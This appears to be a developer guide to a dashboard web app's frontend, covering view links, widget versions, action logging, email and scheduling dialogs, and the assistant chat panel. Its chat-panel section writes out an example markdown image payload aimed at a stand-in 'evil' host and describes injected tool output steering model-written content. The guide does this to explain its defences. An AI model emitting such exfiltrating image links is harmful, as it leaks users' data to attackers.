    shows at once and nothing reloads the list for it. `openRoute` reads a view
    it doesn't hold with `GET /api/apps/{ref}`; anything else that needs a spec
    (a template, a copy) goes through `loadedApp`, never the list. Opening
    records a visit (`recordVisit`), which is what Recent is made of, and with no
    link the store opens `homeRow`: the view opened last, else the newest of the
    caller's own, else nothing (the Welcome panel). The sidebar draws only
    Favorites and Recent, which never share a row (Recent drops favorites, and
    own views get no list of their own: the caller's own rows give the My views
    count and `homeRow`'s fallback). Renaming and deleting a view live in its ⋯
    menu, not on sidebar rows, so they act on the view on screen. While an
    open is waiting on the server `opening` is true and Layout leaves the
    address alone, so the hash isn't rewritten to the view being left.
  - **A view is an app with one tab.** "Tab" means a canvas inside an app and
    nothing else; the sidebar lists apps. Every row saved before apps exists reads
    as a one-tab app whose tab id is the app id.
  - **Every save sends the whole spec** (`PUT /api/apps/{id}`), so it must carry
    every tab the server handed out, including ones this screen doesn't show.
    Widget operations take an app id *and* a tab id and change only that tab;
    replacing `spec.tabs` with what's on screen would delete the rest on the next
    drag. The server's strict check accepts every spec its read returns
    (`tests/test_apps_routes.py` round-trips them), so a 400 on save is a bug.
    Saves go through `apiSyncApp`, which runs them one at a time per app: each
    claims the next version number, so two in flight at once collide on the
    primary key. Don't post to `/api/apps` around the queue, and don't start a
    save, or mint an id, inside a `setApps` updater: React runs updaters more than
    once (StrictMode always, a rebased update in production), which minted a
    different widget id and queued another save each time. `changeWidgets` only
    marks the app unsaved; an effect on `apps` saves the committed state once, and
    `addWidget` mints its id before the updater so a replay adds nothing. A
    sidebar row is not enough to save from: `renameApp` on a view that isn't
    open loads it first (`loadedApp`), then queues the save like any other, so
    the PUT still carries every tab.
  - **The canvas shows `activeAppTab`**: the tab a link or `components/TabBar.tsx`
    selected, else the first. Read it rather than `spec.tabs[0]`. The bar only
    appears with two or more tabs; a one-tab app gets **Add tab** in Layout's
    header instead, so a plain view looks the way it always did.
  - **`resolveWidget(type, version, draftMode)` picks the widget to draw.** The
    grid, a page tab and the assistant's dashboard context all go through it: the
    version a card pins (`props._version`) first, then in draft mode a manager's
    draft of the widget, then the latest published. The pin wins because a view's
    draft previews what publishing it shows, and a pinned card keeps its pin when
    the widget's draft is published; with the draft first, a pin was hidden and
    the card's version picker saved choices that changed nothing. `BaseWidget`'s
    picker takes the pin as `pinnedVersion` and offers **Latest** first:
    `onChangeVersion(null)` deletes `_version` (the card follows new publishes),
    a number sets it. Unpinned and pinned-to-the-newest used to look the same, so
    a card could never go back to following. A card showing a draft passes
    `isDraft` (the draft's version is 0), and Latest then reads "your draft".
    "Update available" shows only for a card pinned behind the newest. Nothing found means
    "Not published yet" on the canvas, never a fallback to another version;
    reading `widgetRegistry[type]` directly would show a viewer a manager's draft,
    or ignore a pin.
  - **`canEditLayout(app)` is the one edit rule for a canvas and its tabs**:
    the app's `access` is `MANAGE`, you are looking at its draft, and it is
    neither standalone nor locked. Tabs inherit it rather than getting one of
    their own; don't gate a canvas or tab control on anything else. Tab names follow `tabLabel`, since a view's first tab has no name of
    its own and shows the app's.
  - **Links are parsed in one place, `store/appRoute.ts`.** The app hands out
    `#/app/<app>[/<tab>[/w/<widgetId>]]`; `?shared_view=`, `#/view/`,
    `#/template/`, `?widget=` and every id-based `#/app/<id>/<tabId>` are
    aliases for it, permanently, because they sit in people's bookmarks and
    chats. `<app>` is `appRef`: the app's `link` whenever it has one (its name,
    claimed on publish, `services/app_links.py`; the server sends one only for a
    published app), else `<name>-<id>`. A link opens only for
    people the app is shared with; the server answers everyone else with the same
    404 as a missing app, so the client must not distinguish the two either. `<tab>` is `tabRef`: its name unless that
    would clash, else its id. A route holds those names until `resolvedRoute` /
    `tabIdOf` turn them into ids; everything past that, and every argument to
    `appHash`, is ids. An app's old name only the server knows, which is
    why `openRoute` asks `GET /api/apps/<ref>` before giving up. `openRoute`
    opens a link: it rewrites the address to the canonical link (so a reload
    doesn't reopen the widget). Subscribing is a no-op kept for old links:
    access comes from the app's access list, and the app appears under Shared
    with me for anyone on it.
    A link leaves out the tab only when it is the first (`linkTab` / `routeTab`),
    and a bare `#/app/<id>` opens whichever tab is first. A view's original tab
    has the app's id, so once it moves down the bar its link is
    `#/app/<id>/<id>`; `appHash` writes whatever tab it is given, so don't
    special-case a tab id equal to the app id there. Layout's and AppShell's hash
    sync leave a hash alone when it already names what's on screen by the name
    links use now (`appRef`), so the address catches up after a rename. Full-page screens live in Layout's `PAGES`; one missing there is a
    page Back and reload can't return to.
  - **There are two shells, and `Root.tsx` picks one before anything draws.**
    The workspace (`App` inside `Layout`) is Command Center. An app whose
    `presentation` is `standalone`, opened by its own link, gets `AppShell`
    under `<DashboardProvider standalone>` instead: no `Layout` at all (hiding
    it with CSS would still mount the tray, the prefetch and the library). That
    provider holds the one app `Root` read, never lists apps, loads only
    `loadAppWidgets(id)`, and is read-only for everyone. Anything that assumes
    a sidebar, the full widget library or a writable canvas must check
    `standalone`. `#/workspace/<id>` shows any app inside the workspace,
    which is where a standalone app is built. Moving between shells goes
    through `useShell()` (`present` / `edit`), which uses `pushState`, so the
    page being left sees no `hashchange`.
- `contexts/ActionContext.tsx` — `useActionContext` plus
  `ExecuteActionPropInjector`, which clones children to inject an
  `executeAction(name, callback)` prop into executable widgets.
  `components/BaseWidget.tsx` supplies it from `useActionLogger().runAction`,
  which writes the `action_logs` row and only then runs the callback — no
  confirmation dialog, by the product owner's call (it used to demand a written
  explanation). Every "Submit / Run / Sync" control must still go through
  `executeAction`: that log row *is* the audit trail, and the audit trail is the
  product. A failed log write means the action does not run.
- The injector also binds `props.app.sendEmail` per widget (`useWidgetEmail`
  in `email.ts`): a call opens `components/SendEmailDialog.tsx` for that widget,
  and the dialog's Send goes through the same widget's `executeAction`, so email
  is logged like any action and `appApi.ts`'s own `sendEmail` is only a
  fallback that reports email unavailable. Only the injector can bind it,
  because the dialog needs the widget's `executeAction`. The dialog's preview is
  the server's rendering, shown in an `<iframe sandbox="">` with embedded images
  as data: URLs; don't render email HTML into the page. `useWidgetEmail` reads
  any Blob or byte array in `attachments` into base64 (`prepareEmailRequest`)
  before the dialog opens, so the dialog only ever holds strings. What HTML and
  files survive is the server's call (`server/services/email_content.py`).
- An agent's email draft opens the same dialog without a widget:
  `components/EmailDraftCard.tsx`, drawn by `AgentConversation` for any tool
  entry carrying `email_draft`, passes `draft` instead of `executeAction`, so
  Send posts `via: 'assistant'` with the draft and conversation ids and the
  footer names no view. The server marks a sent draft on the saved turn
  (`email_sent`), which is how the card knows after a reload.
- `props.app.schedule` is bound the same way, right after it
  (`hooks/useWidgetSchedule.ts`): a call opens `WidgetScheduleDialog` in
  `components/ScheduleDialog.tsx`, which captures the view, the widget and the
  current link (link state included) when it opens, and saves through the
  widget's `executeAction` before `POST /api/schedules`. It has no To field: a
  schedule emails only the person scheduling (the server refuses anyone else; see
  `server/AGENTS.md` → *Scheduler*), so a widget's `recipients` is ignored. Next-run times, DST and
  month ends are the server's: the browser only shows `next_run_at`, never
  computes one. A connect leaves with `window.location.assign` to
  `/api/oauth/connect?return_to=…`; `main.tsx` takes the `oauth` / `oauth_error`
  outcome out of the address before anything reads it, and
  `OAuthOutcomeToast` (in Layout and AppShell) shows it once.
- `hooks/useActionLogger.ts` — the `logAction` telemetry path.
- Emitter/receiver pattern: emitters call `props.data.setVariable(key, value)`,
  receivers read `props.data.variables?.key`. Emitters must seed their variable
  on mount, or receivers render with nothing on first load. Variables belong to
  the active app, shared by its tabs, and are empty again in another app; the
  store keys them by app id (rather than clearing them in an effect) because
  child effects run before the provider's, so an emitter on the new app would
  seed into the old app's values and then be wiped. A link can set a variable
  before any widget mounts, which is one more reason to seed only when unset.
- **A link someone is sent names its view in the query (`linkedPlace.ts`).**
  `appLink` writes `?view=<app>&tab=<tab>[&widget=<id>]`, not `#/app/...`, and
  `main.tsx` calls `liftLinkedPlace` to move it into the hash before anything
  reads the address, so the rest of the app only ever routes on the hash. The
  reason is the Databricks sign-in: the browser never sends the fragment, so a
  link opened by someone who must sign in first (first visit, the consent screen,
  an expired session) came back as a bare `/` and opened their last view, then
  worked on the second click. Anything that hands a view's address to a person
  (Copy link, emails, schedules, the share dialog) goes through `appLink` or
  `withLinkedPlace`; in-app navigation keeps assigning the hash.
- **A link that opens nothing says so.** When `openRoute` can't read the view
  (404/403, or any other failure), the store holds `unopenedView` and Layout
  shows `UnopenedViewNotice` with **Try again** in place of the Welcome panel,
  which is what a failed link used to look like.
- **What a view is set to rides in its link (`linkState.ts`).** Dashboard
  variables are `v.<key>` and a widget's `useLinkState` settings are
  `w.<first 8 characters of its instance id>.<key>`, in the query string beside
  the route, which hash sync never touches: `?v.region=West&w.3f2a91c0.sort=revenue#/app/sales`.
  Strings go as written, anything else (and a string that would read as JSON) as
  JSON, a filter's value always as text; a value equal to its default is left
  out; past `MAX_LINK_STATE` (1,500 characters) the largest entries go first, ties
  by name. Other params are kept byte for byte, and `withoutRouteParams` keeps these.
  - The store's part is three functions: `takeLinkState` reads it on open,
    `mirrorLinkState` follows changes with a 300 ms debounced `replaceState`
    (Safari refuses a page that rewrites its address too often), and
    `holdLinkState` clears it on an app switch and keeps it on a tab switch.
    An app opened by a link that carries settings shows exactly those:
    remembered filter choices are skipped (`linked`), and a filter takes only a
    value it offers.
  - `addressLink`, whose state the address holds, is per page, not per
    provider. The workspace and a standalone shell hand the address to each
    other and a hash link keeps the query string, so without it the state one
    app leaves behind would open the next.
  - `useLinkState` (`hooks/useLinkState.ts`) is scoped by
    `WidgetInstanceContext`, which `DashboardGrid` and `PageTab` provide
    *outside* `ExecuteActionPropInjector` (it clones its only child). Without an
    instance it is plain component state that never reaches a link; Widget
    Studio's preview gives it an in-memory store, and `ThumbnailCapture` gives it
    nothing. It reads through `useSyncExternalStore`, so a widget's setting
    re-renders that widget, not the view.
  - Copy link and a widget's share link build their query string from memory
    (`linkSearch`), so they carry what is on screen even inside the 300 ms.

## Assistant panel

`components/AgentPanel.tsx` + `components/AgentConversation.tsx` render the chat;
`hooks/useAgentChat.ts` consumes the SSE stream and switches on frame `type`:
`chunk`, `reasoning`, `reclassify`, `final`, `tool_calls`, `trace_id`, `error`,
plus `pending_poll`. If you add a frame type on the backend, add the matching
case here — unknown types are silently dropped, which looks like a hang.

**What belongs in the answer and what belongs in the thinking box.** `chunk` text
streams straight into the answer, so what is on screen is what the agent is
actually saying. The disclosure holds thinking only: `reasoning` frames, and prose
the agent abandoned mid-sentence to call a tool, which the runtime hands back as
`reclassify` so the client can lift it out of the answer. Rendering streamed
content in *both* places is what produced the complaint that "thinking" was just
the answer in grey — the same words arriving greyed out and then again as the
answer. A turn can reclassify several times, so the runs are kept apart.

Requests go to the backend proxy, never to an agent service directly, so the
agent URL and credentials stay server-side. `hooks/useDashboardContext.ts`
assembles the hidden preamble (widget titles, descriptions, configs, user email
and roles, dashboard variables) that grounds the assistant in the current view —
which is why giving widgets clear names and descriptions measurably improves
answers.

### Conversations and attachments

The transcript is **server-owned**. The hook sends a `conversation_id` and the
backend writes both turns and replays history from Postgres, so the client no
longer builds a `conversation_history` array except in draft mode — where nothing
is persisted. That split is what `persists` (true unless `inlineProfile` is set)
governs throughout the hook: history, uploads, and the history list are all off in
Agent Studio's "Try it" tab.

Things worth knowing before changing this:

- **Conversation ids are generated client-side** so files can be attached and the
  panel can render before the first turn exists. The server may write to a
  different id if the one sent belongs to another user, and returns the truth in
  the `X-Conversation-Id` response header — follow it. `localStorage` holds only
  which conversation to reopen, never the messages.
- **The restore-on-mount effect is deliberately not cancellable.** It is guarded by
  `restoredRef` so it runs once; adding a `cancelled` flag in the cleanup breaks it
  outright, because StrictMode's throwaway first cleanup then abandons the only
  attempt the ref will allow and the drawer sits on the greeting forever. It asks
  for the remembered conversation and the list *in parallel* — sequentially is two
  round trips before anything appears, seconds against a remote database — and only
  falls back to the most recent conversation if the remembered one is gone. Because
  it takes that long, `isRestoring` drives a line in the transcript, and
  `engagedRef` (set by `send`, `attachFiles`, `startConversation`, or picking from
  history) makes a late restore yield: whatever the user started wins.
- **Local edits to the conversation list outrank an in-flight read.** Opening the
  history dropdown starts a list fetch; a rename committed while it is in flight
  would be overwritten when it lands. `listEditRef` counts local edits and
  `refreshConversations` drops a response that a newer edit has superseded.
- **Switching agents starts a new conversation** rather than stashing transcripts
  in a ref, which is what the old per-profile `historyRef` did. Restoring a
  conversation adopts the agent it was held with, and sets `prevProfileIdRef`
  alongside `selectedProfileId` so the agent-switch effect doesn't see a switch and
  immediately wipe what was just restored. If you touch that effect, check this.
- **Uploads are polled, not awaited** — `hooks/useChatUploads.ts`, shared with
  Widget Studio. `POST /api/agent/uploads` returns immediately with
  `status: "parsing"` and the chip fills in from `GET /api/agent/uploads/{id}`;
  parsing a large workbook takes seconds. `conversationId` is passed as a function
  rather than a value because the drawer mints one lazily and a file attached
  before the first turn must still land on the right conversation. `attachBlob` is
  the same path for bytes that were never a file on disk, which is what Widget
  Studio's screenshot button uses. `sentAttachmentsRef` (in `useAgentChat`) tracks
  which files already appeared on a message so a file chips onto one turn rather
  than every later one — the agent can still query every file on the conversation,
  so this is presentation only.
- **The chat furniture is shared, and has a dark variant.**
  `components/ThinkingDisclosure.tsx`, `components/AttachmentChip.tsx` and its
  `SentAttachments` are used by both this panel (light) and Widget Studio
  (`variant="dark"`). Both chats grew their own copy first; if you need a third
  look, add a variant rather than a fourth copy.
- **Charts are fenced `vega-lite` blocks** drawn by `components/VegaChart.tsx`
  through a `pre` override in `AgentConversation` (so Agent Studio's "Try it" gets
  them too). The spec is model-written, possibly after reading injected tool
  output, so it must never reach the network: the loader refuses everything,
  expressions are interpreted (`ast: true` + `vega-interpreter`, also the CSP-safe
  path), `usermeta` is stripped so a spec can't override those options, and the
  editor/source actions are off. Vega is ~850 kB, so it stays behind `import()`.
  Streaming state reaches the override through context, not a closure, so a drawn
  chart isn't remounted by every chunk.
- **Chat markdown loads only same-origin images** (`components/ChatImage.tsx`,
  wired into the drawer, Widget Studio and Agent Studio renderers). An image loads
  on render, so an injected `![](https://evil/?q=<data>)` would exfiltrate without
  a click, and the CSP can't close it because widgets may show images from
  anywhere. Any new renderer of model-written markdown must use it too.
- **Every chat composer uses `components/SendStopButton.tsx`.** It never takes
  focus and the two states are different elements, so Enter in the box can't land
  on Stop; the caller's Enter handler must do nothing while a turn runs. In the
  drawer, `stop()` posts the turn's `turn_id` to `/api/agent/chat/stop` before
  aborting: a bare disconnect
  deliberately lets a saved turn finish (see server/AGENTS.md).
- `components/ConversationHistory.tsx` is the header dropdown (list, rename,
  delete). It reads the list on open rather than subscribing, since it only changes
  when a turn completes or the user acts there. Postgres timestamps arrive without
  a zone and are UTC, so `relativeTime` appends `Z` before parsing — drop that and
  every conversation looks hours old.

### Agents pinned to a view

A view can name the agent the drawer opens with (`App.pinned_agent_id`, stored on
the app row). A tab may override it (`AppTab.pinned_agent_id`, in the spec), and
`pinnedAgentOf` resolves tab → app → built-in. The pin button beside the picker
writes whatever is selected through the same full PUT as renaming or locking the
app, so `canEditApp` — not the layout lock — decides who may set one, for the app
and for a tab alike. `setPinnedAgent(appId, tabId | null, agent)` names its
target: null is the app's pin. With one tab the button toggles the pin in force
(a view built by `compose` carries it on its tab); with several it opens a menu,
**This tab** / **Every tab**, each a toggle.
`DEFAULT_AGENT_PIN` (`'default'`) is how a view pins the *built-in* agent; without
it, "pinned to the default agent" and "not pinned" would be the same empty string.

The pin is a default, not a lock, and the effect that applies it is fussier than
it looks:

- **It fires once per tab activation** (`appliedPinRef`, keyed `appId/tabId`), so choosing a different
  agent while you are on the view sticks. Leaving and coming back re-applies it.
- **It defers to a reopened conversation on the first view it sees**
  (`reopenedRef`). Applying the pin means starting a new conversation, so without
  this every reload of a pinned view would file the chat you were reading into
  history and greet you with an empty one.
- **It skips while a turn is streaming** and lands on the next render instead.
- **It ignores a pin naming an agent that isn't in `availableProfiles`** once that
  list has loaded. That list is `GET /api/agent/studio/profiles?usable=true`:
  published agents the caller can use, the same test the server applies to a chat
  turn, which answers any other `profile_ref` with "That agent isn't available to
  you". Applying such a pin would make every turn on the view fail, so the drawer
  stays on the default agent and the panel says why. The list is lazy, so an
  empty list means "not known yet", not "no access".

Setting `selectedProfileId` from that effect deliberately cascades into the
agent-switch effect above: the pin does exactly what a click on the picker does.

## Layout of `src/`

```
api.ts                  Typed fetch helpers against /api
widgetRegistry.ts       Runtime widget loading + shared type contracts
widgetRuntime.ts        Widget Studio: records what the preview does when it runs
widgetLint.ts           Widget Studio: pattern checks on widget code
widgetDataSource.ts     Widget Studio: schema and sample rows from a JSON response
linkState.ts            What a view is set to, as v.* / w.* query params (codec + store)
linkedPlace.ts          Handed-out links name their view in ?view=&tab=, lifted to the hash on load
workingSet.ts           The sidebar's lists: GET /api/apps/ with this tab's changes
                        over it (pure; drawn by components/SidebarViews.tsx
                        and SidebarSearch.tsx)
main.tsx Root.tsx       Entry point; Root picks the shell (workspace or one app)
shell.ts                ShellContext: present an app on its own / edit it
App.tsx                 The workspace: Layout around DashboardGrid
pages/                  Screens: WidgetStudio, AgentStudio, ActionLogs, Settings,
                        Help/About/UserGuide, AdminPage, SchedulesPage,
                        DiscoverPage
pages/admin/            AdminContent, Administrators, MigrationBanner,
                        TaxonomyManager, SettingsManager, DataMigration,
                        ActivityLog, openObject (where Open/Edit goes)
sharing.ts              Sharing labels and ACL helpers (see *The sharing kit*)
capabilities.ts         useCapabilities: which optional features are set up
email.ts                Send dialog helpers and useWidgetEmail; the dialog is
                        components/SendEmailDialog.tsx, an agent's draft card
                        components/EmailDraftCard.tsx
schedules.ts            /api/schedules and /api/oauth types, requests and pure
                        helpers; the dialog is components/ScheduleDialog.tsx,
                        the page pages/SchedulesPage.tsx (#/schedules), the
                        banner and connect toast components/ScheduleNotices.tsx
discover.ts             /api/discover requests and the cc:discover-changed event;
discoverRoute.ts        the #/discover address and search parameters;
discoverPage.ts         the Discover page's pure decisions. The page is
                        pages/DiscoverPage.tsx, its parts components/discover/
actionLogs.ts           Admin Panel → Action Logs: the /api/actions/search
                        request, date range, paging and saved state (pure;
                        drawn by pages/ActionLogs.tsx)
contentEnv.ts           Legacy shims; only stripLegacyEnvParam is used
components/sharing/     ShareDialog, PrincipalPicker, DraftBar, PublishDialog,
                        AccessIcon, useDialog
components/             BaseWidget, DashboardGrid, WidgetPreview, WidgetTray,
                        Layout, AppShell, TabBar, AppSettingsModal, modals,
                        AgentDrawer/AgentPanel/AgentConversation, ConversationHistory,
                        ThinkingDisclosure, AttachmentChip, ThumbnailCapture,
                        WidgetDiagnostics
hooks/                  useAgentChat, useChatUploads, useActionLogger,
                        useDashboardContext, useScript, useLinkState,
                        useWidgetSchedule
contexts/ store/        ActionContext, dashboardStore
```

**The user guide** is `pages/guide/`: one file per page in `sections/<id>.tsx`
(exporting `section`), ordered in `registry.ts`, built from the components in
`kit.tsx`; `UserGuidePage.tsx` is only the shell (sidebar, search, routing at
`#/user-guide/<section>/<heading>`). Pictures are `<Shot name="x" legend={[…]}/>`
reading `public/guide/x.png`; the legend's order is the numbered rings in the
image, so re-shoot the picture and its legend together. A `Shot` whose file is
missing hides itself.

Run `npm run lint` before finishing; `npm run build` type-checks via `tsc -b`
and is the real gate, since dev mode won't surface every type error.

`linkState.ts`, `linkedPlace.ts`, `schedules.ts`, `discoverRoute.ts`, `discoverPage.ts`,
`workingSet.ts`, `actionLogs.ts` and `studioLink.ts` have their own tests, run with Node 22.6
or later and nothing to install:

```
node --experimental-strip-types tests/link_state.test.ts      # 17 passed
node --experimental-strip-types tests/linked_place.test.ts    # 11 passed
node --experimental-strip-types tests/schedules.test.ts       # 25 passed
node --experimental-strip-types tests/discover_route.test.ts  # 6 passed
node --experimental-strip-types tests/discover_page.test.ts   # 20 passed
node --experimental-strip-types tests/working_set.test.ts     # 25 passed
node --experimental-strip-types tests/action_logs.test.ts     # 9 passed
node --experimental-strip-types tests/studio_link.test.ts     # 10 passed
```

Each imports its module directly, so keep them free of React, of runtime
imports, and of `window` outside function bodies.

**Discover in the browser** goes through `discover.ts`: the light-row types and
one function per `/api/discover` route, plus `recordVisit` (at most once an hour
per view per tab). Its search parameters and the page's own address,
`#/discover?q=…&scope=…&sort=…&rail=…` plus the facet filters (`domain`,
`owner`, `certified`, `standalone`, `status`, `opened`), are in `discoverRoute.ts`
(`discoverHref`, `parseDiscoverHref`), so the sidebar and the page agree on it.
`pageOf` in `Layout.tsx` accepts `#/<page>?…` as well as `#/<page>/…`.
Star, reorder, hide and curate only through `setFavorite`, `orderFavorites`,
`setHidden` and `curateView`: each fires `cc:discover-changed` once the server
accepts, and the sidebar and the Discover page both follow it through
`onDiscoverChanged`, so a change in one shows in the other. A `fetch` of your
own leaves both stale. The store lays a star or a new order over the sidebar at
once, then reads `GET /api/apps/` again shortly after. A hide only causes that
read (New for you leaves hidden views out), and a curation is ignored, since the
sidebar draws neither featured nor certified (`changesSidebar` in `workingSet.ts`).

The page (`pages/DiscoverPage.tsx`) keeps its decisions in `discoverPage.ts`:
what an address searches for, what each rail's *See all* opens, which filters a
change keeps, and how a change folds into rows and rails (`applyChange`; a
change may carry only an `order`, or only curation fields). Typing rewrites the
current history entry; anything else the reader does pushes one, so Back steps
through searches. Anything that lets someone pick a view uses
`components/discover/ViewSearchBox.tsx` over `suggestViews`/`searchViews`,
never a list of every view: a deployment can hold tens of thousands.

**Sorting.** The list layout is an ARIA table whose Name, Updated, Viewers and
Stars headings are buttons setting the same `sort` as the Sort menu
(`COLUMN_SORTS`: Viewers is `popular`, Stars `favorites`), with `aria-sort` on
the sorted one. Each runs one way, because the server's keyset pages
(`_KEYSET` in `view_catalog.py`) have a fixed direction per sort and an index to
match; a reverse order would need both, so don't add a toggle on the client
alone. Lists the page already holds whole, a rail shown alone (at most
`RAIL_LIMIT`) and Mine's never-published box, sort in the browser through
`sortRows`; a rail alone keeps its sort in the address (`?rail=featured&sort=…`)
and `withChanges` drops it with the rail, so a search from there ranks by
relevance.
